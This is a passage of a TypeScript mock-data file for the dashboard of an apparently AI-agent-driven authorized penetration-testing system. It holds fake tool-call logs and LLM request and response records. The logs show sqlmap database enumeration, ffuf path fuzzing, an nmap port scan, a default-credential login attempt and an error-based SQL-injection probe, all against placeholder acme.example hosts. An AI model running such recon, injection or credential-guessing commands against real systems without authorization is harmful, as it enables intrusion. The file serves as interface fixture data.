    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… 搜索结果页 …</html>",
    is_error: false,
    created_at: T("2026-08-09T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.example/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-08-09T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "ffuf -u https://api.acme.example/FUZZ -w common.txt -mc 200,401,403" }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-08-09T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-08-09T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.acme.example/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-08-09T02:20:00Z"),
  },
];

// ── LLM 录制（/llm/records、/llm/records/{id}）──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-08-09T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "默认",
    session_id: "exp1-worker-i13",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-08-09T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "默认",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-08-09T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "默认",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-08-09T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "默认",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests（已退避重试）",
  },
];

// Distinct tasks with counts, derived from llmRecords above (task picker).
const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: L("你是一个授权渗透测试系统的「执行者」…（省略）","You are the 'executor' of an authorized pentest system… (abridged)","Ты — «исполнитель» авторизованной пентест-системы… (сокращено)","あなたは許可されたペネトレ基盤の「実行者」…（省略）","당신은 승인된 침투 시스템의 '실행자'…(생략)"),
        messages: [{ role: "user", content: L("开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。","Starting the intent from the system prompt: do only this, write back only facts, stop when done.","Выполняю намерение из системного промпта: только его, только факты, стоп по завершении.","システムプロンプトのこの intent を実行開始：これのみ、事実のみ書き戻し、完了で停止。","시스템 프롬프트의 이 의도 실행 시작: 이것만, 사실만 기록, 완료 시 중지.") }],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          { type: "text", text: L("对 search?q= 做注入探测，先用报错型 payload 验证。","Probe search?q= for injection — start with an error-based payload.","Проверяем search?q= — начнём с error-based payload.","search?q= へ注入探査。まずエラーベース payload で検証。","search?q= 인젝션 탐지, 오류 기반 payload로 먼저 검증.") },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.example/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // HTTP 原文：请求含被归一化视图丢弃的完整工具 schema，响应为原始 SSE 帧。
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        { type: "text", text: L("你是一个授权渗透测试系统的「执行者」…（省略）","You are the 'executor' of an authorized pentest system… (abridged)","Ты — «исполнитель» авторизованной пентест-системы… (сокращено)","あなたは許可されたペネトレ基盤の「実行者」…（省略）","당신은 승인된 침투 시스템의 '실행자'…(생략)"), cache_control: { type: "ephemeral" } },
      ],
      messages: [{ role: "user", content: L("开始执行 system 提示里的这条意图：只做它、只产生事实、做完即停。","Starting the intent from the system prompt: do only this, write back only facts, stop when done.","Выполняю намерение из системного промпта: только его, только факты, стоп по завершении.","システムプロンプトのこの intent を実行開始：これのみ、事実のみ書き戻し、完了で停止。","시스템 프롬프트의 이 의도 실행 시작: 이것만, 사실만 기록, 완료 시 중지.") }],
      tools: [
        {
          name: "bash",
          description: "在目标环境中执行一条 shell 命令并返回其输出。",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"对 search?q= 做注入探测。"}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.example/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}
